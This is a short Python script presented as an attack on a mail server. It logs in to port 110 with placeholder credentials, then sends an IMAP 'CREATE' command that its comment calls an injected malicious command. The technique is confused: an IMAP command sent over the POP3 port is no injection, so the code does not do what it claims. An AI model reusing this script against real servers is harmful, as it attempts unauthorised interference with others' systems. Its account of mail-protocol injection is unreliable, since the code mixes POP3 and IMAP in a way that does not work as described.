import socket                                                                                     
                                                                                                   
 target = "www.example.com"                                                                        
 port = 110                                                                                        
 cmd = "A002 CREATE \"INBOX.haxor\"\r\n"                                                           
                                                                                                   
 s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)                                             
 s.connect((target, port))                                                                         
                                                                                                   
 # Send initial authorization (you'd need valid credentials)                                       
 s.send(b"USER username\r\n")                                                                      
 s.recv(1024)                                                                                      
 s.send(b"PASS password\r\n")                                                                      
 s.recv(1024)                                                                                      
                                                                                                   
 # Inject our malicious command                                                                    
 s.send(cmd.encode())                                                                              
 response = s.recv(1024)                                                                           
 s.close()                                                                                         
                                                                                                   
 print(f"Server response: {response.decode()}") 
